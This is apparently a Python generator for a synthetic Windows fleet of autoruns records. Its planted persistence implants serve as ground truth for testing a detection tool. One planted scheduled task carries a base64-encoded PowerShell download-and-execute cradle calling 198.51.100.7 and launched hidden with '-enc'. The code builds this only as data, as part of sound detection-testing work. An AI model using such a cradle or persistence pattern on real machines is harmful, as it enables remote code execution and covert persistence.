"""Synthetic fleet with ground truth. Everything is derived from one seed.

The fleet has 400 Windows hosts in four departments. Each host gets about 120 autoruns rows:
a shared Windows baseline, department software, per-user apps living under per-host user
names, browsers in version folders, GUID-named in-house tasks and hardware-specific drivers.

Planted items (the ground truth the evaluation looks for):

* ``run-key-svchost``: an unsigned ``svchost.exe`` in a random folder under ``%APPDATA%\\Microsoft``
  on three hosts.
* ``trojan-updater``: the vendor updater with a different, unsigned hash on two of its 380 hosts.
* ``encoded-powershell-task``: a scheduled task running ``powershell -enc ...`` on four hosts.
* ``wmi-consumer``: a WMI event-consumer entry on one host.

Benign rarities (must not outrank the implants): finance-only accounting software, a signed dev
tool on five engineering hosts, admin tools on the 20 IT hosts. Benign noise that only
canonicalisation removes: an unsigned in-house ClickOnce app on 300 hosts and GUID-named
unsigned tasks of an in-house inventory agent on every host.
"""

from __future__ import annotations

import base64
import hashlib
import json
import random
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from rarestack.canon import is_random_name
from rarestack.ingest import write_autoruns, write_inventory
from rarestack.models import Entry, Inventory

DEFAULT_SEED = 138
DEPARTMENTS = (
    ("finance", "FIN", 120),
    ("engineering", "ENG", 160),
    ("sales", "SAL", 100),
    ("it", "IT", 20),
)
OS_BUILDS = ("10.0.19045", "10.0.22621", "10.0.22631")

LOC_RUN_MACHINE = r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
LOC_RUN_USER = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
LOC_SERVICES = r"HKLM\System\CurrentControlSet\Services"
LOC_TASKS = "Task Scheduler"
LOC_WINLOGON = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
LOC_WMI = "WMI Database Entries"

MS = "Microsoft Corporation"
SYS32 = r"C:\Windows\System32"

SERVICE_NAMES = (
    "BITS wuauserv Dhcp Dnscache EventLog LanmanServer LanmanWorkstation mpssvc nsi Power "
    "ProfSvc RpcSs SamSs Schedule SENS ShellHWDetection Spooler SysMain themes TrkWks "
    "W32Time WinDefend Winmgmt WpnService AudioSrv BFE CryptSvc DcomLaunch Dhcp DPS "
    "FontCache gpsvc iphlpsvc LSM netprofm NlaSvc PlugPlay seclogon StorSvc TimeBrokerSvc "
    "UserManager UsoSvc VaultSvc WlanSvc wscsvc"
).split()
TASKS = (
    ("Maintenance", "WinSAT", "winsat.exe"),
    ("Maintenance", "ScheduledDefrag", "defrag.exe"),
    ("Diagnosis", "Scheduled", "sdiagnhost.exe"),
    ("DiskCleanup", "SilentCleanup", "cleanmgr.exe"),
    ("UpdateOrchestrator", "Schedule Scan", "usoclient.exe"),
    ("UpdateOrchestrator", "Reboot", "musnotification.exe"),
    ("WindowsUpdate", "Scheduled Start", "sihclient.exe"),
    ("Defender", "Windows Defender Scheduled Scan", "mpcmdrun.exe"),
    ("Defender", "Windows Defender Cleanup", "mpcmdrun.exe"),
    ("Defender", "Windows Defender Verification", "mpcmdrun.exe"),
    ("Time Synchronization", "SynchronizeTime", "w32tm.exe"),
    ("Registry", "RegIdleBackup", "regidlebackup.exe"),
    ("RecoveryEnvironment", "VerifyWinRE", "reagentc.exe"),
    ("Power Efficiency Diagnostics", "AnalyzeSystem", "powercfg.exe"),
    ("Servicing", "StartComponentCleanup", "dism.exe"),
    ("Task Manager", "Interactive", "taskmgr.exe"),
    ("WDI", "ResolutionHost", "wdi.exe"),
    ("Windows Error Reporting", "QueueReporting", "wermgr.exe"),
    ("Customer Experience", "Consolidator", "wsqmcons.exe"),
    ("DeviceDirectoryClient", "RegisterDevice", "deviceenroller.exe"),
    ("Shell", "FamilySafetyMonitor", "wpcmon.exe"),
    ("Speech", "SpeechModelDownloadTask", "speechmodeldownload.exe"),
    ("StateRepository", "MaintenanceTasks", "staterepository.exe"),
    ("NetTrace", "GatherNetworkInfo", "gathernetworkinfo.vbs"),
    ("Location", "Notifications", "locationnotificationwindows.exe"),
    ("BrokerInfrastructure", "BgTaskRegistrationMaintenanceTask", "bgtaskreg.exe"),
)
COMMON_DRIVERS = (
    "ntfs tcpip afd ndis disk partmgr volmgr fltmgr mup ksecdd cng http netbt rdbss srv2"
).split()
HARDWARE_MODELS = {
    "latitude": ("dell", "Dell Technologies"),
    "thinkpad": ("lnv", "Intel Corporation"),
    "elitebook": ("hpq", "Intel Corporation"),
    "surface": ("srf", "Microsoft Corporation"),
}
HARDWARE_DRIVER_SUFFIXES = ("hid", "pmgr", "wmi", "audio", "bt", "nic", "gfx", "tpm")
RUN_COMMON = (
    ("SecurityHealth", rf"{SYS32}\SecurityHealthSystray.exe", MS, LOC_RUN_MACHINE),
    (
        "Windows Defender Notification",
        r"C:\Program Files\Windows Defender\MpUXSrv.exe",
        MS,
        LOC_RUN_MACHINE,
    ),
    (
        "OneNote Quick Launch",
        r"C:\Program Files\Microsoft Office\root\Office16\ONENOTEM.EXE",
        MS,
        LOC_RUN_MACHINE,
    ),
    (
        "Adobe Acrobat Synchronizer",
        r"C:\Program Files\Adobe\Acrobat DC\Acrobat\AdobeCollabSync.exe",
        "Adobe Inc.",
        LOC_RUN_MACHINE,
    ),
)

FIRST = (
    "alex bianca chen dmitri elena farid grace hugo irene jonas kavya liam mira nils omar "
    "priya quinn rosa sven tara uma viktor wen yara zane"
).split()
LAST = (
    "arnold brandt castro doyle ellis fisher garcia hayes ibrahim jensen kaplan lindqvist "
    "moreno nakamura okafor patel quist rossi silva tanaka ueda vargas weber xu yilmaz "
    "zielinski"
).split()

KNOWN_EXTENSIONS = frozenset(
    "exe dll sys bat cmd ps1 vbs vbe js jse wsf hta lnk tmp dat log msi cpl scr com ini xml".split()
)


def _sha(basis: str) -> str:
    return hashlib.sha256(basis.encode()).hexdigest()


def _md5(basis: str) -> str:
    return hashlib.md5(basis.encode(), usedforsecurity=False).hexdigest()


@dataclass
class Fleet:
    hosts: dict[str, list[Entry]]
    inventory: Inventory
    truth: dict[str, Any]
    users: dict[str, str] = field(default_factory=dict)


class _Builder:
    def __init__(self, seed: int) -> None:
        self.rng = random.Random(seed)

    def random_name(
        self, length: int, alphabet: str = "abcdefghijklmnopqrstuvwxyz0123456789"
    ) -> str:
        while True:
            token = "".join(self.rng.choice(alphabet) for _ in range(length))
            if is_random_name(token):
                return token

    def clickonce_segment(self) -> str:
        while True:
            stem = self.random_name(8)
            ext = "".join(self.rng.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(3))
            if ext not in KNOWN_EXTENSIONS and not ext.isdigit():
                return f"{stem}.{ext}"

    def weighted(self, options: list[tuple[str, float]]) -> str:
        names, weights = zip(*options, strict=True)
        return self.rng.choices(names, weights)[0]


def _row(
    host: str,
    category: str,
    location: str,
    name: str,
    image: str,
    *,
    launch: str | None = None,
    company: str = MS,
    signer: str | None = None,
    version: str = "",
    basis: str | None = None,
    profile: str = "System-wide",
    enabled: bool = True,
    description: str = "",
) -> Entry:
    digest_basis = basis if basis is not None else f"{image.lower()}|{version}"
    return Entry(
        host=host,
        location=location,
        entry=name,
        enabled=enabled,
        category=category,
        profile=profile,
        description=description or name,
        company=company,
        image_path=image,
        version=version,
        launch_string=image if launch is None else launch,
        md5=_md5(digest_basis) if digest_basis else "",
        sha256=_sha(digest_basis) if digest_basis else "",
        signer=company if signer is None else signer,
    )


def _baseline(host: str, hardware: str, os_build: str) -> list[Entry]:
    rows: list[Entry] = []
    for name in SERVICE_NAMES:
        rows.append(
            _row(
                host,
                "Services",
                LOC_SERVICES,
                name,
                rf"{SYS32}\{name.lower()}.dll",
                launch=rf"{SYS32}\svchost.exe -k netsvcs -p",
                version=os_build,
                signer="Microsoft Windows",
                company=MS,
            )
        )
    for group, task, exe in TASKS:
        rows.append(
            _row(
                host,
                "Scheduled Tasks",
                LOC_TASKS,
                rf"\Microsoft\Windows\{group}\{task}",
                rf"{SYS32}\{exe}",
                version=os_build,
                signer="Microsoft Windows",
            )
        )
    for name in COMMON_DRIVERS:
        rows.append(
            _row(
                host,
                "Drivers",
                LOC_SERVICES,
                name,
                rf"{SYS32}\drivers\{name}.sys",
                version=os_build,
                signer="Microsoft Windows",
            )
        )
    prefix, vendor = HARDWARE_MODELS[hardware]
    for suffix in HARDWARE_DRIVER_SUFFIXES:
        rows.append(
            _row(
                host,
                "Drivers",
                LOC_SERVICES,
                f"{prefix}{suffix}",
                rf"{SYS32}\drivers\{prefix}{suffix}.sys",
                version="1.0",
                company=vendor,
                signer=vendor,
            )
        )
    for name, image, company, location in RUN_COMMON:
        rows.append(_row(host, "Logon", location, name, image, company=company, version="1.0"))
    rows.append(
        _row(
            host,
            "Winlogon",
            LOC_WINLOGON,
            "Userinit",
            rf"{SYS32}\userinit.exe",
            version=os_build,
            signer="Microsoft Windows",
        )
    )
    rows.append(
        _row(
            host,
            "Winlogon",
            LOC_WINLOGON,
            "Shell",
            r"C:\Windows\explorer.exe",
            version=os_build,
            signer="Microsoft Windows",
        )
    )
    rows.append(
        _row(
            host,
            "Scheduled Tasks",
            LOC_TASKS,
            r"\Adobe Acrobat Update Task",
            r"C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\AdobeARM.exe",
            company="Adobe Inc.",
            version="1.0",
        )
    )
    rows.append(
        _row(
            host,
            "Scheduled Tasks",
            LOC_TASKS,
            r"\GoogleUpdateTaskMachineCore",
            r"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe",
            launch=r'"C:\Program Files (x86)\Google\Update\GoogleUpdate.exe" /c',
            company="Google LLC",
            version="1.3.36.372",
        )
    )
    rows.append(
        _row(
            host,
            "Logon",
            LOC_RUN_MACHINE,
            "Legacy Sync Client",
            r"C:\Program Files\Legacy Sync\lsync.exe",
            company="Northwind Traders",
            version="2.1",
            enabled=False,
        )
    )
    return rows


def _browsers(host: str, b: _Builder) -> list[Entry]:
    chrome = b.weighted(
        [
            ("121.0.6167.85", 0.4),
            ("120.0.6099.130", 0.3),
            ("119.0.6045.199", 0.2),
            ("118.0.5993.118", 0.1),
        ]
    )
    edge = b.weighted([("121.0.2277.83", 0.5), ("120.0.2210.144", 0.3), ("119.0.2151.97", 0.2)])
    return [
        _row(
            host,
            "Services",
            LOC_SERVICES,
            "GoogleChromeElevationService",
            rf"C:\Program Files\Google\Chrome\Application\{chrome}\elevation_service.exe",
            company="Google LLC",
            version=chrome,
        ),
        _row(
            host,
            "Services",
            LOC_SERVICES,
            "MicrosoftEdgeElevationService",
            rf"C:\Program Files (x86)\Microsoft\Edge\Application\{edge}\elevation_service.exe",
            version=edge,
        ),
        _row(
            host,
            "Scheduled Tasks",
            LOC_TASKS,
            r"\MicrosoftEdgeUpdateTaskMachineCore",
            r"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe",
            launch=r'"C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe" /c',
            version="1.3.185.17",
        ),
    ]


def _per_user_apps(host: str, user: str, b: _Builder) -> list[Entry]:
    rows: list[Entry] = []
    home = rf"C:\Users\{user}"
    teams_ver = b.weighted([("1.6.00.4472", 0.5), ("1.6.00.1381", 0.3), ("1.5.00.23861", 0.2)])
    teams_dir = rf"{home}\AppData\Local\Microsoft\Teams"
    rows.append(
        _row(
            host,
            "Logon",
            LOC_RUN_USER,
            "com.squirrel.Teams.Teams",
            rf"{teams_dir}\current\Teams.exe",
            launch=rf'{teams_dir}\Update.exe --processStart "Teams.exe"',
            version=teams_ver,
            profile=user,
            basis=f"teams|{teams_ver}",
        )
    )
    od_ver = b.weighted([("23.226.1031", 0.5), ("23.201.1005", 0.3), ("23.184.0903", 0.2)])
    rows.append(
        _row(
            host,
            "Logon",
            LOC_RUN_USER,
            "OneDrive",
            rf"{home}\AppData\Local\Microsoft\OneDrive\OneDrive.exe",
            launch=rf'"{home}\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background',
            version=od_ver,
            profile=user,
            basis=f"onedrive|{od_ver}",
        )
    )
    if b.rng.random() < 0.92:
        slack_ver = b.weighted([("4.36.140", 0.5), ("4.35.131", 0.3), ("4.34.121", 0.2)])
        rows.append(
            _row(
                host,
                "Logon",
                LOC_RUN_USER,
                "com.squirrel.slack.slack",
                rf"{home}\AppData\Local\slack\app-{slack_ver}\slack.exe",
                launch=rf'"{home}\AppData\Local\slack\app-{slack_ver}\slack.exe" --startup',
                company="Slack Technologies",
                version=slack_ver,
                profile=user,
                basis=f"slack|{slack_ver}",
            )
        )
    if b.rng.random() < 0.88:
        rows.append(
            _row(
                host,
                "Logon",
                LOC_RUN_USER,
                "ZoomLauncher",
                rf"{home}\AppData\Roaming\Zoom\bin\Zoom.exe",
                launch=rf'"{home}\AppData\Roaming\Zoom\bin\Zoom.exe" --startup',
                company="Zoom Video Communications",
                version="5.17.1",
                profile=user,
                basis="zoom|5.17.1",
            )
        )
    return rows


def _inventory_agent(host: str, b: _Builder) -> list[Entry]:
    rows = []
    for exe in ("collect.exe", "upload.exe"):
        guid = str(_guid(b.rng))
        image = rf"C:\ProgramData\InvAgent\{{{guid}}}\{exe}"
        rows.append(
            _row(
                host,
                "Scheduled Tasks",
                LOC_TASKS,
                rf"\InvAgent\{{{guid}}}",
                image,
                launch=rf'"{image}" --host {host.upper()} --task {{{guid}}}',
                company="",
                signer="",
                version="0.9.4",
                basis=f"invagent|{exe}",
            )
        )
    return rows


def _guid(rng: random.Random) -> str:
    h = "".join(rng.choice("0123456789abcdef") for _ in range(32))
    return f"{h[:8]}-{h[8:12]}-{h[12:16]}-{h[16:20]}-{h[20:]}"


def _clickonce(host: str, user: str, b: _Builder) -> Entry:
    store = rf"C:\Users\{user}\AppData\Local\Apps\2.0"
    image = rf"{store}\{b.clickonce_segment()}\{b.clickonce_segment()}\ledgerlink.exe"
    return _row(
        host,
        "Logon",
        LOC_RUN_USER,
        "LedgerLink",
        image,
        launch=r"rundll32.exe dfshim.dll,ShOpenVerbApplication1 http://apps.corp.example/ledgerlink/ledgerlink.application",
        company="",
        signer="",
        version="4.2.0.0",
        profile=user,
        basis="clickonce|ledgerlink|4.2.0.0",
    )


def _department_software(host: str, dept: str, b: _Builder, flags: dict[str, bool]) -> list[Entry]:
    rows: list[Entry] = []
    if dept == "finance":
        rows.append(
            _row(
                host,
                "Logon",
                LOC_RUN_MACHINE,
                "Fabrikam Accounting",
                r"C:\Program Files\Fabrikam Accounting\fabacct.exe",
                company="Fabrikam Inc",
                version="12.4",
            )
        )
        rows.append(
            _row(
                host,
                "Logon",
                LOC_RUN_MACHINE,
                "Fabrikam Excel Add-in",
                r"C:\Program Files\Fabrikam Accounting\fabxl.exe",
                company="Fabrikam Inc",
                version="12.4",
            )
        )
        rows.append(
            _row(
                host,
                "Services",
                LOC_SERVICES,
                "FabrikamReportService",
                r"C:\Program Files\Fabrikam Accounting\fabsvc.exe",
                company="Fabrikam Inc",
                version="12.4",
            )
        )
        if flags.get("ledger_sync"):
            rows.append(
                _row(
                    host,
                    "Services",
                    LOC_SERVICES,
                    "LedgerSync",
                    r"C:\Program Files\LedgerSync\ledgersync.exe",
                    company="",
                    signer="",
                    version="1.0",
                    basis="ledgersync|1.0",
                )
            )
    elif dept == "engineering":
        rows.append(
            _row(
                host,
                "Services",
                LOC_SERVICES,
                "com.docker.service",
                r"C:\Program Files\Docker\Docker\com.docker.service",
                company="Docker Inc",
                version="4.26.1",
            )
        )
        rows.append(
            _row(
                host,
                "Logon",
                LOC_RUN_MACHINE,
                "Northwind Code",
                r"C:\Program Files\Northwind Code\nwcode.exe",
                company="Northwind Traders",
                version="3.8",
            )
        )
        rows.append(
            _row(
                host,
                "Scheduled Tasks",
                LOC_TASKS,
                r"\GitCredentialRefresh",
                r"C:\Program Files\Git\mingw64\bin\git-credential-manager.exe",
                company="Northwind Traders",
                version="2.4",
            )
        )
        if flags.get("buildwatch"):
            rows.append(
                _row(
                    host,
                    "Services",
                    LOC_SERVICES,
                    "BuildWatch",
                    r"C:\Tools\buildwatch\buildwatch.exe",
                    company="",
                    signer="",
                    version="0.7",
                    basis="buildwatch|0.7",
                )
            )
        if flags.get("devtool"):
            rows.append(
                _row(
                    host,
                    "Services",
                    LOC_SERVICES,
                    "LitwareAgent",
                    r"C:\Program Files\Litware IDE\ls-agent.exe",
                    company="Litware Inc",
                    version="2.2",
                )
            )
    elif dept == "sales":
        rows.append(
            _row(
                host,
                "Logon",
                LOC_RUN_MACHINE,
                "Tailspin CRM",
                r"C:\Program Files\Tailspin CRM\tscrm.exe",
                company="Northwind Traders",
                version="9.1",
            )
        )
        rows.append(
            _row(
                host,
                "Logon",
                LOC_RUN_MACHINE,
                "Softphone",
                r"C:\Program Files\Fabrikam Voice\fabvoice.exe",
                company="Fabrikam Inc",
                version="6.0",
            )
        )
        if flags.get("crm_bridge"):
            rows.append(
                _row(
                    host,
                    "Logon",
                    LOC_RUN_MACHINE,
                    "CRM Bridge",
                    r"C:\Tools\crmbridge\crmbridge.exe",
                    company="",
                    signer="",
                    version="1.3",
                    basis="crmbridge|1.3",
                )
            )
    else:
        admin_tools = (
            ("PsExec Service", r"C:\Program Files\Sysinternals\psexesvc.exe", MS),
            ("Sysmon", r"C:\Windows\Sysmon64.exe", MS),
            (
                "Remote Admin Agent",
                r"C:\Program Files\Wintech\RemoteAdmin\wtra.exe",
                "Wintech Utilities LLC",
            ),
            (
                "Patch Orchestrator",
                r"C:\Program Files\Wintech\Patch\wtpatch.exe",
                "Wintech Utilities LLC",
            ),
            (
                "Backup Console",
                r"C:\Program Files\Wintech\Backup\wtbackup.exe",
                "Wintech Utilities LLC",
            ),
            ("RSAT Sync", r"C:\Program Files\Wintech\Rsat\wtrsat.exe", "Wintech Utilities LLC"),
            (
                "Network Probe",
                r"C:\Program Files\Wintech\Probe\wtprobe.exe",
                "Wintech Utilities LLC",
            ),
            ("Asset Scanner", r"C:\Program Files\Wintech\Scan\wtscan.exe", "Wintech Utilities LLC"),
        )
        for name, image, company in admin_tools:
            rows.append(
                _row(host, "Services", LOC_SERVICES, name, image, company=company, version="5.1")
            )
    return rows


def _pick(rng: random.Random, pool: list[str], n: int) -> set[str]:
    return set(rng.sample(pool, n))


def generate_fleet(seed: int = DEFAULT_SEED) -> Fleet:
    """Build the whole fleet. The same seed always yields byte-identical data."""
    b = _Builder(seed)
    rng = b.rng
    hosts_by_dept: dict[str, list[str]] = {}
    departments: dict[str, str] = {}
    for dept, prefix, count in DEPARTMENTS:
        names = [f"{prefix.lower()}-{i:04d}" for i in range(1, count + 1)]
        hosts_by_dept[dept] = names
        departments.update({n: dept for n in names})
    all_hosts = sorted(departments)

    taken: set[str] = set()
    users: dict[str, str] = {}
    for host in all_hosts:
        while True:
            name = rng.choice(FIRST)[0] + rng.choice(LAST)
            if rng.random() < 0.3:
                name += str(rng.randint(2, 99))
            if name not in taken:
                taken.add(name)
                users[host] = name
                break

    clickonce_hosts = _pick(rng, all_hosts, 300)
    legacy_backup = _pick(rng, all_hosts, 25)
    tailspin_print = _pick(rng, all_hosts, 15)
    ledger_sync = _pick(rng, hosts_by_dept["finance"], 60)
    buildwatch = _pick(rng, hosts_by_dept["engineering"], 80)
    devtool = _pick(rng, hosts_by_dept["engineering"], 5)
    crm_bridge = _pick(rng, hosts_by_dept["sales"], 50)

    trojan_hosts = {rng.choice(hosts_by_dept["engineering"]), rng.choice(hosts_by_dept["sales"])}
    implant_hosts = {
        rng.choice(hosts_by_dept["finance"]),
        rng.choice(hosts_by_dept["engineering"]),
        rng.choice(hosts_by_dept["sales"]),
    }
    ps_hosts = set(rng.sample(hosts_by_dept["finance"], 2)) | {
        rng.choice(hosts_by_dept["engineering"]),
        rng.choice(hosts_by_dept["sales"]),
    }
    wmi_host = rng.choice(hosts_by_dept["finance"])

    fleet: dict[str, list[Entry]] = {}
    implant_dirs: dict[str, str] = {}
    for host in all_hosts:
        dept = departments[host]
        user = users[host]
        hardware = b.weighted([(m, 1.0) for m in sorted(HARDWARE_MODELS)])
        os_build = b.weighted([(v, w) for v, w in zip(OS_BUILDS, (0.5, 0.3, 0.2), strict=True)])
        rows = _baseline(host, hardware, os_build)
        rows += _browsers(host, b)
        rows += _per_user_apps(host, user, b)
        rows += _inventory_agent(host, b)
        flags = {
            "ledger_sync": host in ledger_sync,
            "buildwatch": host in buildwatch,
            "devtool": host in devtool,
            "crm_bridge": host in crm_bridge,
        }
        rows += _department_software(host, dept, b, flags)
        if host in clickonce_hosts:
            rows.append(_clickonce(host, user, b))
        if host in legacy_backup:
            rows.append(
                _row(
                    host,
                    "Scheduled Tasks",
                    LOC_TASKS,
                    r"\LegacyBackup",
                    r"C:\Tools\legacybackup\lbackup.exe",
                    company="",
                    signer="",
                    version="3.0",
                    basis="legacybackup|3.0",
                )
            )
        if host in tailspin_print:
            rows.append(
                _row(
                    host,
                    "Services",
                    LOC_SERVICES,
                    "TailspinPrintHelper",
                    r"C:\Program Files\Tailspin Toys\printhelp.exe",
                    company="Tailspin Toys",
                    version="1.8",
                )
            )
        if dept != "it":
            trojan = host in trojan_hosts
            rows.append(
                _row(
                    host,
                    "Scheduled Tasks",
                    LOC_TASKS,
                    r"\Contoso\Update",
                    r"C:\Program Files\Contoso\Update\updater.exe",
                    company="" if trojan else "Contoso Ltd",
                    signer="" if trojan else "Contoso Ltd",
                    version="3.2.1.0",
                    basis="contoso-updater|trojan" if trojan else "contoso-updater|3.2.1.0",
                )
            )
        if host in implant_hosts:
            folder = b.random_name(12)
            implant_dirs[host] = folder
            rows.append(
                _row(
                    host,
                    "Logon",
                    LOC_RUN_USER,
                    "Microsoft Service Host",
                    rf"C:\Users\{user}\AppData\Roaming\Microsoft\{folder}\svchost.exe",
                    launch=rf'"%APPDATA%\Microsoft\{folder}\svchost.exe"',
                    company="",
                    signer="",
                    version="10.0.19041.1",
                    profile=user,
                    basis="implant-svchost",
                )
            )
        if host in ps_hosts:
            payload = base64.b64encode(
                f"iex (iwr http://198.51.100.7/s?h={host}).Content".encode("utf-16-le")
            ).decode()
            image = rf"{SYS32}\WindowsPowerShell\v1.0\powershell.exe"
            rows.append(
                _row(
                    host,
                    "Scheduled Tasks",
                    LOC_TASKS,
                    r"\Microsoft\Windows\Maintenance\CacheSync",
                    image,
                    launch=f"{image} -nop -w hidden -enc {payload}",
                    company=MS,
                    signer="Microsoft Windows",
                    version="10.0.19041.1",
                    basis=f"powershell|{os_build}",
                )
            )
        if host == wmi_host:
            rows.append(
                _row(
                    host,
                    "WMI",
                    LOC_WMI,
                    "SystemUpdateConsumer",
                    r"C:\ProgramData\wbemcache\hlp.exe",
                    launch=r"C:\ProgramData\wbemcache\hlp.exe -s",
                    company="",
                    signer="",
                    version="",
                    basis="implant-wmi",
                )
            )
        fleet[host] = rows

    inventory = Inventory(
        departments=departments,
        os_builds={
            h: b.weighted([(v, w) for v, w in zip(OS_BUILDS, (0.5, 0.3, 0.2), strict=True)])
            for h in all_hosts
        },
    )
    truth = {
        "seed": seed,
        "items": [
            {
                "id": "run-key-svchost",
                "label": "unsigned svchost.exe in a random %APPDATA% folder",
                "hosts": sorted(implant_hosts),
                "pattern": r"appdata.*svchost\.exe",
                "hash_disagreement": False,
            },
            {
                "id": "trojan-updater",
                "label": "trojanised vendor updater (hash disagreement)",
                "hosts": sorted(trojan_hosts),
                "pattern": r"contoso.*updater\.exe",
                "hash_disagreement": True,
            },
            {
                "id": "encoded-powershell-task",
                "label": "scheduled task running powershell -enc",
                "hosts": sorted(ps_hosts),
                "pattern": r"powershell\.exe.* -enc",
                "hash_disagreement": False,
            },
            {
                "id": "wmi-consumer",
                "label": "WMI event-consumer entry",
                "hosts": [wmi_host],
                "pattern": r"wbemcache",
                "hash_disagreement": False,
            },
        ],
    }
    return Fleet(fleet, inventory, truth, users)


def write_fleet(fleet: Fleet, out_dir: Path) -> None:
    """Write ``hosts/<HOST>.csv``, ``inventory.csv`` and ``truth.json`` under ``out_dir``."""
    out = Path(out_dir)
    hosts_dir = out / "hosts"
    hosts_dir.mkdir(parents=True, exist_ok=True)
    for host, entries in fleet.hosts.items():
        write_autoruns(hosts_dir / f"{host.upper()}.csv", entries)
    write_inventory(out / "inventory.csv", fleet.inventory)
    (out / "truth.json").write_text(json.dumps(fleet.truth, indent=2) + "\n", encoding="utf-8")
